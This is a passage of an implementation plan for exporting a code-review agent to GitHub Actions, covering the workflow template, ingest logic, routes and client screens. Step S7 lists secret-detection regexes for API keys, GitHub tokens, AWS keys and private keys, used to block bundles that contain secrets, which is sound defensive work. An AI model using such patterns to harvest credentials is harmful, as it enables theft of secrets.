- Tests: with the step — covered by the it tests of S13
- Skills: drizzle-orm-patterns, postgresql-table-design, onion-architecture
- Depends on: S4
- Check: `cd server && pnpm db:generate` then `scripts/check.sh server typecheck`; `grep -ci "drop" <new migration .sql>` prints 0

### S7. ci domain, constants and workflow generator
- Package / layer: server / domain
- ACs: server AC-3–AC-13, AC-15, AC-19, AC-26, AC-27, AC-32, AC-33, AC-34, AC-35, AC-39; Resolved 3, 5, 9
- Context:
  - The ACs are quoted in S1; the names and signatures are fixed by S1.
  - Workflow shape (all constant except the `types:` list, the `pull-requests:` level and the `DEVDIGEST_POST_AS`
    value, which come from enums):
    - first line `# devdigest-workflow: v1`;
    - `on.pull_request.types`;
    - `permissions: { contents: read, pull-requests: write | read }`;
    - one job `review` with `if: github.event.pull_request.head.repo.full_name == github.repository`,
      `runs-on: ubuntu-latest`, `timeout-minutes: 15`.
  - Workflow steps, in order:
    1. `actions/checkout@v4`;
    2. `actions/setup-node@v4` (node 22);
    3. "Restore .devdigest from the base commit": `env: BASE_SHA: ${{ github.event.pull_request.base.sha }}`; the
       constant `run:` does `git fetch --no-tags --depth=1 origin "$BASE_SHA"`, then `rm -rf .devdigest`, then
       `git checkout "$BASE_SHA" -- .devdigest` only if `git cat-file -e "$BASE_SHA:.devdigest"`;
    4. "DevDigest review": env `OPENROUTER_API_KEY: ${{ secrets.OPENROUTER_API_KEY }}`,
       `GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}`, `PR_NUMBER: ${{ github.event.pull_request.number }}`,
       `DEVDIGEST_POST_AS: <value>`; the constant `run:` prints `::notice::` and exits 0 when
       `.devdigest/runner/index.js` is missing, else runs `node .devdigest/runner/index.js`;
    5. `actions/upload-artifact@v4`, `if: always()`, `name: devdigest-result`, `path: devdigest-result.json`,
       `if-no-files-found: ignore`.
  - Secret regexes are bounded (server INSIGHTS 2026-11-29):
    - `/sk-[A-Za-z0-9_-]{20,200}/`;
    - `/ghp_[A-Za-z0-9]{36}/`;
    - `/github_pat_[A-Za-z0-9_]{22,255}/`;
    - `/AKIA[0-9A-Z]{16}/`;
    - `/-----BEGIN [A-Z ]{0,40}PRIVATE KEY-----/`.
    Text is scanned only up to 1 MB per file; the runner path is skipped.
  - `ingestDecision`:
    - `skipped` → ignore;
    - no artifact and `success` → ignore;
    - no artifact otherwise → `failed`/`no_artifact`;
    - too large, failing `CiResultArtifact.safeParse(JSON.parse)`, or `containsSecret` → `failed`/`invalid_artifact`;
    - else `ok`, with status `no_findings` when `findings_count === 0`, otherwise `succeeded`.
  - `ciRunFields` takes `pr_number`, `head_sha`, `html_url` and `ran_at` (`run_started_at ?? created_at`) from the run
    only (AC-35).
  - `domain.ts` reads no clock (`now` is a parameter).
- Agent: implementer — Lane: server
- Files: `server/src/modules/ci/constants.ts`, `server/src/modules/ci/domain.ts`, `server/src/modules/ci/workflow.ts` (all new)
- Do: implement to the S1 tests. `workflow.ts` is a pure string template (no `yaml` import). `buildManifest` returns
  the object; YAML text is produced by the adapter in S8. `WorkflowRunMeta`, `CiRunFields` and `IngestDecision` are
  declared in `domain.ts` (ports import them, never the reverse — server INSIGHTS 2026-11-26).
- Tests: existing (tdd): `server/test/ci-domain.test.ts`, `server/test/ci-workflow.test.ts` — do not modify
- Skills: onion-architecture, zod, security
- Depends on: S1, S4
- Check: `scripts/check.sh server typecheck deps test -- test/ci-domain.test.ts test/ci-workflow.test.ts`

### S8. ci ports and adapters (Actions API, YAML, zip, runner bundle)
- Package / layer: server / ports + adapters
- ACs: server AC-1 (runner size), AC-3 (YAML), AC-14, AC-23, AC-29, AC-32, AC-33; spec "Assumptions and risks"
- Context:
  - AC-14: if the runner bundle is not available → 409 `runner_bundle_missing` with the build command.
  - NFR: the runner bundle is read once and cached.
  - Research on 2026-12-20:
    - `workflows/{file}/runs` accepts a file name; its behaviour for a workflow only on a branch is unknown;
    - fork runs have an empty `pull_requests[]`;
    - the artifact download is a 302 and Octokit returns an `ArrayBuffer` typed `unknown`;
    - "Actions: read" covers all four endpoints.
  - Server INSIGHTS 2026-11-28: the `fflate` size is declared, so check inflated bytes.
  - An adapter may import a module's `ports.ts`, `domain.ts` and `constants.ts` only.
- Agent: implementer — Lane: server
- Files:
  - `server/src/modules/ci/ports.ts` (new):
    - `CiAgents = Pick<AgentStore, 'getById' | 'list'>` shape, declared locally as an interface returning `Agent`;
    - `CiSkills { effectiveSkills(agentId): Promise<EffectiveSkill[]> }`;
    - `CiRepos { findByFullName(ws, fullName); list(ws) }` returning `Repo`;
    - `CiPulls { listForRepo(repoId): Promise<{ number: number; title: string }[]> }`;
    - `CiGitHub = Pick<GitHubClient, 'commitFiles' | 'findOpenPr' | 'openPullRequest' | 'getFileContent'>`;
    - `CiActions`:
      - `listCompletedWorkflowRuns(repo: RepoRef, workflowFile: string, limit: number): Promise<WorkflowRunMeta[]>`;
      - `findRunArtifact(repo, runId: number, name: string): Promise<{ id: number; size_bytes: number; expired: boolean } | null>`;
      - `downloadArtifactFile(repo, artifactId: number, fileName: string, maxBytes: number): Promise<{ text: string } | { tooLarge: true } | null>`;
    - `YamlWriter { stringify(value: unknown): string }`;
    - `ZipWriter { zip(files: { path: string; contents: string }[]): Uint8Array }`;
    - `RunnerBundle { read(): Promise<string | null> }`;
    - `ExternalRunWriter { insertExternalRun(v: ExternalRunValues): Promise<{ id: string }> }`;
    - `CiStore` (the methods S10 implements);
    - `Clock = () => Date`.
  - `server/src/adapters/ci/index.ts` (new):
    - `YamlTextWriter` (`yaml.stringify`, `lineWidth: 0`);
    - `FflateZipWriter` (`zipSync` with UTF-8 bytes);
    - `FileRunnerBundle(path)` (reads once and caches the text, returns null on ENOENT, caches the null only for 5 s so a
      fresh build is picked up).
  - `server/src/adapters/github/octokit.ts` (changed): `implements GitHubClient, CiActions`.
    - `listCompletedWorkflowRuns`: `actions.listWorkflowRuns({ workflow_id: file, status: 'completed', per_page: limit })`.
      On 404, fall back to `actions.listWorkflowRunsForRepo({ event: 'pull_request', status: 'completed', per_page: 100 })`
      filtered by `path === '.github/workflows/' + file`, then sliced to `limit`. Map `pull_requests?.[0]?.number ?? null`.
    - `findRunArtifact`: `actions.listWorkflowRunArtifacts` filtered by name.
    - `downloadArtifactFile`: `actions.downloadArtifact({ archive_format: 'zip' })`; `data instanceof ArrayBuffer` check;
      `unzipSync` with a filter for `fileName`; return `{ tooLarge: true }` when the declared or inflated size >
      `maxBytes`; a 410 → null.
  - `server/src/adapters/mocks.ts` (changed): `MockGitHubClient implements GitHubClient, CiActions`.
    - new options: `workflowRuns?: WorkflowRunMeta[] | 'throw'`, `artifacts?: Record<number, { id; size_bytes; expired }>`,
      `artifactFiles?: Record<number, string>`, `commitError?: { status: number; message: string }`,
      `prError?: { status; message }`, `openPr?: { url: string } | null`;
    - every call recorded in `calls`;
    - keep the existing defaults.
  - `server/src/platform/config.ts` (changed): `runnerBundlePath` from `DEVDIGEST_RUNNER_BUNDLE`, default
    `resolve(process.cwd(), '../agent-runner/dist/index.js')`.
  - `server/test/ci-actions-adapter.test.ts` (new): Octokit adapter with a stubbed `octokit` object.
- Do: as above. `CiStore`'s method names are listed under S10. Do not name a `CiStore` method like an existing method
  of another port with a different arity (server INSIGHTS 2026-12-13).
- Tests: with the step — `server/test/ci-actions-adapter.test.ts`:
  - happy path: runs mapped, `pr_number` null for an empty `pull_requests`;
  - edge: 404 → fallback filtered by `path`;
  - edge: an oversize artifact → `{ tooLarge: true }`.
- Skills: onion-architecture, security
- Depends on: S7
- Check: `scripts/check.sh server typecheck deps test -- test/ci-actions-adapter.test.ts`

### S9. reviews: insert entry point for an external (CI) run
- Package / layer: server / repository (reviews module)
- ACs: server AC-30
- Context:
  - AC-30: one `agent_runs` row with `source = 'ci'`, the installation's agent, `pr_id` null, `ran_at`, `duration_ms`,
    `cost_usd`, `findings_count`, `blockers` and `status`.
  - Worktree rule: this is the only sanctioned change outside `ci/`. Do not touch `reviews/ports.ts`, `service.ts` or
    `run-executor.ts` (SPEC-05 changes them in parallel).
- Agent: implementer — Lane: server
- Files: `server/src/modules/reviews/repository/external-run.repo.ts` (new), `server/src/modules/reviews/repository.ts`
  (one method)
- Do:
  - `insertExternalRun(db, v: { workspaceId; agentId: string | null; ranAt: Date; durationMs: number | null; costUsd: number | null; findingsCount: number | null; blockers: number | null; status: 'done' | 'failed'; error: string | null }): Promise<{ id: string }>`
    inserts with `source: 'ci'`, `prId: null`, `provider/model: null`;
  - `deleteExternalRun(db, id)` is not needed;
  - `ReviewRepository.insertExternalRun(v)` delegates to it.
  - The parameter type is declared in `external-run.repo.ts` and structurally matches `ExternalRunValues` in
    `ci/ports.ts` (no cross-module import).
- Tests: with the step — covered by `server/test/ci-ingest.it.test.ts` (S13)
- Skills: drizzle-orm-patterns, onion-architecture
- Depends on: S6
- Check: `scripts/check.sh server typecheck deps`

### S10. ci repository
- Package / layer: server / repository
- ACs: server AC-21, AC-24, AC-25, AC-31, AC-36, AC-38, AC-39
- Context:
  - AC-21: upsert per (agent, repo, target), keeping `installed_at`.
  - AC-36: stored rows only, filtered by period (default 7 days), agent, repository and status; newest first; at most
    200 rows plus `truncated`.
  - AC-38: every query is scoped by `workspace_id`.
  - Rows stop at the repository; each method returns a contract or domain type.
- Agent: implementer — Lane: server
- Files: `server/src/modules/ci/repository.ts` (new)
- Do: `CiRepository implements CiStore`:
  - `upsertInstallation(v)`: `onConflictDoUpdate` on the unique index; `installed_at` unchanged;
  - `installationsForAgent(ws, agentId)`;
  - `installationsForWorkspace(ws)`;
  - `installationForRepo(ws, repo): { agent_id } | undefined` (for AC-24);
  - `setInstallationState(id, state, checkedAt)`;
  - `touchChecked(id, at)`;
  - `claimRun(v): Promise<string | null>`: insert `ci_runs`, `onConflictDoNothing` on `github_run_id`, returning the id
    or null;
  - `linkRun(ciRunId, agentRunId)`;
  - `releaseRun(ciRunId)`;
  - `latestRunByInstallation(ws, installationIds): Map<id, { ran_at; status }>`;
  - `listRuns(ws, q: { since: Date; agentId?; repo?; status?; limit: 201 })`: rows ordered `ran_at desc`; the service
    cuts to 200 and sets `truncated`.
  - Private row → contract mappers. No business decision in the repository.
- Tests: with the step — covered by S13 it tests
- Skills: drizzle-orm-patterns, onion-architecture
- Depends on: S6, S8
- Check: `scripts/check.sh server typecheck deps`

### S11. ci service: preview, export, zip, installations, update
- Package / layer: server / service
- ACs: server AC-1, AC-2, AC-3, AC-14, AC-15, AC-16, AC-17, AC-18, AC-19, AC-20, AC-21, AC-22, AC-23, AC-24, AC-25,
  AC-26, AC-27, AC-28, AC-38; Resolved 1, 2, 5, 9
- Context:
  - AC-1: the preview answers 5 paths for one enabled skill: `.devdigest/agents/<slug>.yaml`, one `.devdigest/skills/<slug>.md`
    per enabled linked skill, `.devdigest/memory.jsonl` (empty), `.devdigest/runner/index.js` (`editable: false`,
    `contents: ""`, `size_bytes`) and the workflow.
  - AC-2: the repository is not imported in the workspace → 404, no GitHub call.
  - AC-17: one `commitFiles` to `devdigest/ci` from `repos.default_branch`, then the PR URL.
  - AC-18: nothing is written to the default branch.
  - AC-19: edits are used except for the runner.
  - AC-20: an open PR is reused (`findOpenPr`), with no second `openPullRequest`.
  - AC-21: the installation is upserted with `state = pr_open`, `last_checked_at = now`, `options`, `config_hash`,
    `generator_version`, `pr_url`.
  - AC-22: GitHub refuses → 502 `github_refused` with GitHub's message, and no installation row.
  - AC-23: the zip holds the same paths and contents as the export (with the full runner), no GitHub call.
  - AC-24: another agent already installed in this repo → 409 `repo_has_other_agent` naming it (preview and export).
  - AC-25: the installations list, with `outdated` and the latest run.
  - AC-27: the config hash = sha256 (`node:crypto`) of the canonical JSON of `{ manifest: buildManifest(...), skills: [{ slug, body }] }`;
    the export options are not part of it.
  - AC-28: "Update" re-exports every outdated installation from its stored `options` (overwrites edits) and answers one
    result per installation; a GitHub failure of one becomes that entry's `error`, not a 502 for the whole request.
  - The manifest text = `versionComment() + '\n' + yaml.stringify(manifest)`.
  - The skill file contents are the skill `body`.
- Agent: implementer — Lane: server
- Files: `server/src/modules/ci/service.ts` (new), `server/test/ci-service.test.ts` (new)
- Do: `CiService` with
  `deps: { agents; skills; repos; store; github: () => Promise<CiGitHub>; yaml; zip; runner; clock }` and methods:
  - `preview(ws, agentId, input)`;
  - `export(ws, agentId, input)`;
  - `zip(ws, agentId, input)`;
  - `installations(ws, agentId)`;
  - `update(ws, agentId)`.
  Shared private `buildBundle(ws, agentId, opts, { fullRunner })` does, in order:
  1. load the agent (404 if foreign);
  2. resolve the repo by `full_name` (404);
  3. check `installationForRepo` (409 for another agent);
  4. read the runner (409 if null);
  5. assign slugs; build the manifest and workflow; assemble the files;
  6. compute the hash.
  The export and zip paths then apply edits and run the secret scan (422). GitHub errors from `commitFiles`,
  `findOpenPr` and `openPullRequest` are wrapped as `UpstreamError('github_refused', err.message)`.
  `NotConfiguredError` (no token) passes through unchanged.
- Tests: with the step — `server/test/ci-service.test.ts` with hand-written in-memory fakes for every port:
  - AC-14: runner null → 409 `runner_bundle_missing`;
  - AC-27: export, then change the fake agent's `ci_fail_on` → `installations()[0].outdated === true`;
  - AC-28: two installations, one outdated → one `commitFiles`.
- Skills: onion-architecture, security
- Depends on: S7, S8, S10
- Check: `scripts/check.sh server typecheck deps test -- test/ci-service.test.ts test/ci-domain.test.ts`

### S12. ci ingest: refresh and runs list
- Package / layer: server / service
- ACs: server AC-16, AC-26, AC-29, AC-30, AC-31, AC-32, AC-33, AC-34, AC-35, AC-36, AC-37, AC-38, AC-39; Resolved 3, 4, 7, 8
- Context:
  - AC-29: list the completed runs of `devdigest-review.yml` for every installation in the workspace; ingest each run not
    seen before, at most 50 per installation.
  - AC-26 / Resolved 4: the state check only while not `active`. The order is `getFileContent(WORKFLOW_PATH, default_branch, 64 KB)`;
    if missing, `findOpenPr(CI_BRANCH)`. Budget ≤ 3 + 2·N, 1 + 2·N once active.
  - AC-37: one installation failing is listed in `errors`; the others are ingested.
  - AC-39: an automatic refresh skips an installation with `last_checked_at` < 30 s ago; `manual: true` never skips.
    Any refresh sets `last_checked_at`.
  - Claim order (accepted): `store.claimRun` (null → already ingested, skip); then `runs.insertExternalRun`; then
    `store.linkRun`. If `insertExternalRun` throws → `store.releaseRun`, record an error for that installation,
    continue.
  - Status: `agent_runs.status` = `done` for `ok`, `failed` for `failed` (with `error` = reason); `ci_runs.status` =
    `succeeded | no_findings | failed`, with `reason`.
  - Known ids are skipped before any artifact call, to keep the 2·N budget.
  - List (AC-36):
    - `since = now − period_days`;
    - at most 200 rows; `truncated` if the store returned 201;
    - `pr_title` and `repo_id` by grouping the rows by repo → `repos.findByFullName` → `pulls.listForRepo`;
    - agent names from `agents.list(ws)`; a deleted agent → `agent: null`.
  - AC-38: the `agent_id` filter of another workspace → 404.
- Agent: implementer — Lane: server
- Files: `server/src/modules/ci/ingest.ts` (new), `server/test/ci-ingest-service.test.ts` (new)
- Do: `CiIngestService` with `deps: { store; repos; agents; pulls; runs: ExternalRunWriter; github: () => Promise<CiGitHub>; actions: () => Promise<CiActions>; clock }`
  and methods `refresh(ws, { manual })` → `CiRefreshReport`, and `listRuns(ws, query)` → `CiRunList`.
- Tests: with the step — `server/test/ci-ingest-service.test.ts` with fakes:
  - AC-37: installation 2 of 3 throws → one error, the runs of 1 and 3 stored;
  - AC-39: fake clock, an automatic refresh at +10 s makes no Actions call, a manual one does;
  - AC-26: three state cases (active / pr_open / pr_closed);
  - Resolved 4: an `active` installation makes no `getFileContent` call;
  - claim order: `insertExternalRun` throws → `releaseRun` called.
- Skills: onion-architecture, security
- Depends on: S7, S8, S9, S10
- Check: `scripts/check.sh server typecheck deps test -- test/ci-ingest-service.test.ts`

### S13. ci routes, wiring and integration tests
- Package / layer: server / routes + composition root
- ACs: server AC-1, AC-2, AC-16, AC-17, AC-18, AC-19, AC-20, AC-21, AC-22, AC-23, AC-24, AC-25, AC-28, AC-29, AC-30,
  AC-31, AC-32, AC-36, AC-38
- Context:
  - Routes: `POST /agents/:id/ci/preview` (body `CiExportInput`; `files` ignored) → `CiPreview`;
    `POST /agents/:id/export-ci` → `CiExport`; `POST /agents/:id/export-ci/zip` → `application/zip`;
    `GET /agents/:id/ci/installations` → `CiInstallation[]`; `POST /agents/:id/ci/update` → `CiUpdateResult`;
    `POST /ci/refresh` (body `z.preprocess((b) => b ?? {}, CiRefreshInput)`) → `CiRefreshReport`;
    `GET /ci/runs` (querystring `CiRunsQuery`) → `CiRunList`.
  - AC-16: no LLM call on any CI route.
  - AC-30: `GET /pulls/:id/runs` is unchanged by an ingested run.
  - Server INSIGHTS 2026-11-29: tests needing `getContext` are `*.it.test.ts`.
  - Validation errors are 422.
- Agent: implementer — Lane: server
- Files:
  - `server/src/modules/ci/routes.ts` (new): construct `CiRepository`, `CiService` and `CiIngestService` at the top of
    the plugin from container getters;
  - `server/src/modules/ci/index.ts` (new): type exports only;
  - `server/src/modules/index.ts`: `ci` entry;
  - `server/src/platform/container.ts`:
    - `ContainerOverrides.githubActions?: CiActions`;
    - `async githubActions(): Promise<CiActions>`: the override, else the cached `OctokitGitHubClient` (keep a typed
      `_octokit` field next to `_github`; reset it in `invalidateSecretCaches`);
    - `runnerBundle` getter (`new FileRunnerBundle(config.runnerBundlePath)`);
  - `server/test/ci.it.test.ts` (new), `server/test/ci-ingest.it.test.ts` (new).
- Do: each handler is `getContext`, one service call and a status code. Wire `agents: container.agentsRepo`,
  `skills: container.skillsService`, `repos: container.repoStore`, `pulls: container.pullStore`,
  `runs: container.reviewRepo`, and `github: () => container.github()`. Tests pass the same `MockGitHubClient` instance
  as `github` and `githubActions`, and a fake runner bundle. To inject a fake runner bundle in tests, add
  `ContainerOverrides.runnerBundle?: RunnerBundle`.
- Tests: with the step:
  - `server/test/ci.it.test.ts`:
    - AC-1: two linked skills, one disabled → 5 paths, the runner not editable with `contents: ""`;
    - AC-2: 404 with no GitHub call;
    - AC-16: the LLM mock records no call across all routes;
    - AC-17 and AC-18: one `commitFiles` on `devdigest/ci` with base = the default branch, one `openPullRequest`,
      no ref targeting the default branch;
    - AC-19: an edited workflow is committed byte for byte; an edited runner is ignored;
    - AC-20: `openPr` set → no `openPullRequest`;
    - AC-21: export twice → one row, `installed_at` unchanged;
    - AC-22: `commitError` 403 → 502 with the text, no row;
    - AC-23: unzip equals the export's files, GitHub untouched;
    - AC-24: A then B → 409 naming A;
    - AC-25: every field present;
    - AC-28: update with one outdated installation;
    - AC-38: a foreign agent → 404 on preview, export, installations and update.
  - `server/test/ci-ingest.it.test.ts`:
    - AC-29: two runs → two ingested;
    - AC-30: both rows linked, `pr_id` null, `GET /pulls/:id/runs` unchanged;
    - AC-31: refresh ×3 → one row of each;
    - AC-32: `failure` with no artifact → `failed`/`no_artifact`; `skipped` and `success` with no artifact → no row;
    - AC-36: the agent filter, `ran_at desc`, 201 rows → 200 + `truncated`, GitHub untouched;
    - AC-38: a foreign `agent_id` on `/ci/runs` → 404.
- Skills: fastify-best-practices, onion-architecture, zod
- Depends on: S9, S10, S11, S12
- Check: `scripts/check.sh server typecheck deps test -- test/routes-smoke.test.ts` then
  `scripts/check.sh server it -- test/ci.it.test.ts test/ci-ingest.it.test.ts` (needs Docker; if the implementer has
  none, it reports "not run" and the plan-verifier or main session runs it)

### S14. Client data layer: API blob, CI hooks, messages
- Package / layer: client / lib
- ACs: client AC-5, AC-7, AC-12, AC-21, AC-23, AC-31, AC-32, AC-33 (data side); supports all client ACs
- Context:
  - Data flows `page → hook → api.ts`.
  - Client INSIGHTS:
    - query keys only in `query-keys.ts`;
    - `meta: { errorUi: "inline" }` for mutations that render their own error;
    - a new namespace must be added to `render.tsx` `MESSAGES`;
    - no `<…>` in ICU messages.
  - AC-7: after "Fail CI on" saves, installations are refetched.
  - AC-23: the zip request carries the edits.
- Agent: implementer — Lane: client
- Files:
  - `client/src/lib/api.ts`: extract the error parsing into one private function; add `api.postBlob(path, body): Promise<Blob>`;
  - `client/src/lib/download.ts` (new): `saveBlob(blob, filename)` (object URL + temporary anchor + revoke);
  - `client/src/lib/hooks/ci.ts` (new):
    - `useCiInstallations(agentId)`;
    - `useCiPreview(agentId, options | null)`: a query keyed by agent + options, `POST /agents/:id/ci/preview`;
    - `useExportCi()`, `useDownloadCiZip()`, `useUpdateCiConfig()`, `useCiRefresh()`: mutations with inline errors;
      export, update and refresh invalidate installations and runs;
    - `useCiRuns(query)`;
    - `useSetCiFailOn()`: wraps the same PUT as `useUpdateAgent` and also invalidates the agent and its installations;
  - `client/src/lib/hooks/query-keys.ts`: `ci.installations(agentId)`, `ci.preview(agentId, options)`, `ci.runs(query)`;
  - `client/src/lib/hooks/index.ts`: export `./ci`;
  - `client/messages/en/ci.json`: replace the draft keys with the keys the S15–S18 screens use; keep `runs.*` names
    where they fit;
  - `client/src/test/render.tsx`: add `ci` to `MESSAGES`.
- Do: as above. Before replacing `ci.json`, `grep -rn "useTranslations(\"ci" client/src` must show no existing user.
- Tests: with the step — `client/src/lib/hooks/ci.test.tsx` (new): one case where `useDownloadCiZip` posts the edits
  and resolves a Blob; one case where `useCiRuns` builds the query string (read full URLs from
  `vi.mocked(fetch).mock.calls`)
- Skills: frontend-architecture, react-best-practices, react-testing-library
- Depends on: S4
- Check: `scripts/check.sh client typecheck lint deps test -- ci.test`

### S15. Sidebar GLOBAL section and shared CI runs table
- Package / layer: client / components
- ACs: client AC-27, AC-28, AC-29, AC-30, AC-36, AC-37
- Context:
  - AC-27: "CI Runs" in the Global group linking to `/ci-runs` with `aria-current` there (key `ci-runs`, equal to
    `activeKeyFor` — client INSIGHTS 2026-12-13).
  - AC-28: columns Timestamp, Pull request (`#N`, and the title when imported, linking to `/repos/:repoId/pulls/:number`
    when `repo_id` is set), Repository, Agent (hideable), Verdict, Findings by severity, Cost, Duration, Status,
    "Actions ↗".
  - AC-29: the link has `target=_blank` and `rel` including `noopener`, only for `https://github.com/…`.
  - AC-30: newest first.
  - AC-36: status (Completed / No findings / Failed) and verdict (Approve / Comment / Request changes) are separate cells.
  - AC-37: a failed run shows its reason and "—" for verdict, findings, cost and duration.
  - Long text: ellipsis with the full text in `title`. A deleted agent → "—".
  - The icon registry name must exist (check `src/vendor/ui/icons.tsx`).
- Agent: implementer — Lane: client
- Files:
  - `client/src/vendor/ui/nav.ts`: a new `{ section: "GLOBAL", items: [{ key: "ci-runs", label: "CI Runs", icon: <existing>, href: "/ci-runs" }] }` after SKILLS LAB;
  - `client/src/components/app-shell/Sidebar.test.tsx`: one case;
  - `client/src/components/ci-runs-table/` (new): `CiRunsTable.tsx` (prop `hideAgent?: boolean`), `constants.ts`
    (status and verdict → message key maps, `GITHUB_URL_PREFIX`), `helpers.ts` (`sortNewestFirst`, `isActionsUrl`,
    `formatDuration`, `prLabel`), `styles.ts`, `index.ts`, `CiRunsTable.test.tsx`, `helpers.test.ts`.
- Do: as above; cost through the existing cost formatter (search `grep -rnE "function (format|relative)" src` first and
  reuse it).
- Tests: with the step:
  - `helpers.test.ts`: AC-30 three runs; AC-29 URL rule;
  - `CiRunsTable.test.tsx`: AC-28 columns; AC-29 link attributes; AC-36; AC-37;
  - `Sidebar.test.tsx`: AC-27.
- Skills: frontend-architecture, react-best-practices, react-testing-library
- Depends on: S14
- Check: `scripts/check.sh client typecheck lint deps test -- CiRunsTable ci-runs-table Sidebar`

### S16. `/ci-runs` page
- Package / layer: client / app
- ACs: client AC-31, AC-32, AC-32a, AC-33, AC-34, AC-35, AC-38
- Context:
  - AC-31: period 7/30/90 (default 7), agent, repository and status filters, kept in the URL query.
  - AC-32: an automatic refresh POST every 60 s with "auto-refresh on" shown.
  - AC-32a: no automatic refresh while `document.hidden`.
  - AC-33: the "Refresh" button sends `manual: true`, shows progress, and shows per-installation errors naming the
    repository.
  - AC-34: empty → "No CI runs yet" with "Set up CI for an agent" → `/agents`.
  - AC-35: filtered empty → "No runs match these filters" with "Clear filters".
  - AC-38: `truncated` → "Showing the newest 200 runs — narrow the period".
  - A query error → inline error with Retry.
- Agent: implementer — Lane: client
- Files:
  - `client/src/app/ci-runs/page.tsx` (new, thin);
  - `client/src/app/ci-runs/_components/CiRunsView/` (new): `CiRunsView.tsx`, `useAutoRefresh.ts` (interval +
    `visibilitychange`), `constants.ts` (`AUTO_REFRESH_MS = 60_000`, `PERIODS`), `helpers.ts` (`parseFilters`,
    `toQuery`, `hasActiveFilters`), `styles.ts`, `index.ts`, `CiRunsView.test.tsx`, `helpers.test.ts`.
- Do: filters through `useSearchParams` + `router.replace`; the table from `@/components/ci-runs-table`.
- Tests: with the step — `CiRunsView.test.tsx` covers AC-31, AC-32 (fake timers), AC-32a, AC-33, AC-34, AC-35 and
  AC-38; `helpers.test.ts` covers the filter parse/serialize
- Skills: frontend-architecture, next-best-practices, react-best-practices, react-testing-library
- Depends on: S15
- Check: `scripts/check.sh client typecheck lint deps test -- CiRunsView ci-runs`

### S17. Agent CI tab
- Package / layer: client / app (agent editor)
- ACs: client AC-1, AC-2, AC-3, AC-4, AC-4a, AC-5, AC-6, AC-6a, AC-7, AC-8, AC-26 (focus return)
- Context:
  - AC-1: a `CI` tab after `Evals`, reachable as `?tab=ci`.
  - AC-2: no installation → "Not in CI yet" with "Add to CI", which opens the wizard on Target.
  - AC-3: one row per installation with repository, target, state (PR open / Active / PR closed), workflow version, and
    the latest run's status and relative time.
  - AC-4: "Outdated" badge on a row. AC-4a: none outdated → "Update CI config" disabled with a "config is current"
    tooltip.
  - AC-5: progress, then each PR URL as a link, or the server's error inline.
  - AC-6: "Fail CI on" with Critical / Warning + / Never, saved on change.
  - AC-6a: `any` → no option pressed, plus the note "Any — set on the Config tab".
  - AC-7: after a change, the installations show as outdated plus a hint that it reaches CI only after "Update CI config".
  - AC-8: the agent's runs table without the Agent column.
  - AC-26: closing the wizard returns focus to the opener (`Button` does not forward refs — wrap it, client INSIGHTS
    2026-12-06).
  - Client INSIGHTS 2026-12-13: a component that gains a query breaks tests with a bare provider — `AgentEditor.test.tsx`
    must use `renderWithProviders` and mock the new GETs.
- Agent: implementer — Lane: client
- Files:
  - `client/src/app/agents/[id]/constants.ts`: add `{ key: "ci", labelKey: "editor.tabs.ci", icon: <existing> }` after
    evals; update the "Stats and CI" comment;
  - `client/messages/en/agents.json`: `editor.tabs.ci`;
  - `AgentEditor/AgentEditor.tsx`: render `CiTab`;
  - `AgentEditor/AgentEditor.test.tsx`: AC-1 case;
  - `AgentEditor/_components/CiTab/` (new): `CiTab.tsx`, `_components/FailOnSelector/`, `_components/InstallationRow/`,
    `constants.ts` (`FAIL_ON_OPTIONS`, state → key map), `helpers.ts` (`anyOutdated`, `failOnPressed`), `styles.ts`,
    `index.ts`, `CiTab.test.tsx`, `helpers.test.ts`.
- Do: the wizard is opened through a `wizardOpen` state and the `ExportWizard` component of S18. Until S18 lands, the
  import resolves to the S18 folder, so build S17 and S18 in one pass if the typecheck needs it.
- Tests: with the step:
  - `CiTab.test.tsx`: AC-2, AC-3, AC-4, AC-4a, AC-5 (mock update with links; a mock 502 shows the reason), AC-6 (PUT body
    `ci_fail_on: "warning"`), AC-6a, AC-7, AC-8, AC-26 (Escape returns focus to "Add to CI");
  - `helpers.test.ts`.
- Skills: frontend-architecture, react-best-practices, react-testing-library
- Depends on: S15
- Check: `scripts/check.sh client typecheck lint deps test -- CiTab AgentEditor`

### S18. Export wizard
- Package / layer: client / app (agent editor)
- ACs: client AC-9, AC-10, AC-11, AC-12, AC-13, AC-14, AC-15, AC-16, AC-17, AC-18, AC-18a, AC-19, AC-20, AC-21, AC-22,
  AC-23, AC-24, AC-24a, AC-25, AC-26, AC-26a
- Context:
  - AC-9: `ExportWizardSteps` with Target / Preview / Configure / Install; "Back" on steps 2–4, "Continue" on 1–3,
    "Install" on 4.
  - AC-10: GitHub Actions `aria-pressed=true` with a "recommended" badge; CircleCI, Jenkins and Generic CLI disabled with
    a "coming soon" badge.
  - AC-11: a select of the imported repositories, preselected with `activeRepo`; Continue disabled until one is chosen.
  - AC-12: entering Preview requests the preview and lists every path under "FILES TO CREATE", the workflow selected.
  - AC-13: an editable file opens in a monospace textarea and is marked "edited"; the runner shows "read-only" and its
    `size_bytes`, with no editor.
  - AC-14: a loading state; on failure the server's error with "Retry", Continue disabled.
  - AC-15: trigger toggles (`aria-pressed`): opened and synchronize on, reopened off; the last active one cannot be
    turned off.
  - AC-16: "Post results as" radiogroup: GitHub review (default, recommended, with a hint that only it carries a
    verdict), PR comment, None.
  - AC-17: the merge-blocking hint.
  - AC-18: changed options regenerate unedited files (the preview query key changes).
  - AC-18a: edited workflow plus changed options → "Keep my edit" or "Regenerate" before Install.
  - AC-19: "Open a PR with these files" (names the repo, `devdigest/ci` and the file count) and "Download files as a zip".
  - AC-20: text naming `OPENROUTER_API_KEY` as a repository Actions secret, and the workflow-write permission.
  - AC-21: Install disables, shows progress, then the PR link (`href = pr_url`); a double click sends one POST.
  - AC-22: on failure the reason is shown and the zip stays available.
  - AC-23: the zip downloads `devdigest-ci.zip` with the edits in the body.
  - AC-24: `repo_has_other_agent` → names `details.agent_name`, Install disabled.
  - AC-24a: `secret_in_bundle` → names `details.path`, returns to Preview with that file selected.
  - AC-25: "GitHub Action setup docs →" with `href` `https://github.com/DanZhul/dev-digest/blob/main/docs/ci-export.md`
    (one constant).
  - AC-26: `Modal` as a `dialog` named "Export to CI", closing on Escape and the close button.
  - AC-26a: with edits, closing asks for confirmation (an inline confirm panel, not `window.confirm`).
  - Untrusted: file contents only in a textarea, never rendered.
- Agent: implementer — Lane: client
- Files: `AgentEditor/_components/CiTab/_components/ExportWizard/` (new): `ExportWizard.tsx`, `useWizardState.ts`
